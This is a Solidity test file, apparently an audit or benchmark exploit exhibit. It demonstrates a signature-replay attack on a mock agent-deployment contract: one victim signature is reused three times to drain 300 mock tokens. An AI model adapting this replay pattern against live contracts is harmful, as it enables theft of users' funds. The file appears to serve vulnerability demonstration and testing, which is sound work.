// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_102_L00_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    bytes32 internal pid;
    bytes32 internal reqId;
    string internal constant PROPOSAL = "base64ProposalData";
    string internal constant SERVER = "app.crestal.network";
    string internal constant UPDATED = "updatedConfigData";

    function _setup() private {
        victim = vm.addr(0xA11CE);
        attacker = vm.addr(0xB0B);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        pid = bytes32(uint256(0x1234));
        reqId = blueprint.createAgentWithToken(
            pid, PROPOSAL, workerAddress, "serverURL", address(mockToken)
        );
        vm.stopPrank();
    }

    function _sign() private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, UPDATED, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        bytes memory sig = _sign();

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqId, UPDATED, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqId, UPDATED, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqId, UPDATED, sig
        );
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 300e18, "replay did not drain victim");
    }
}
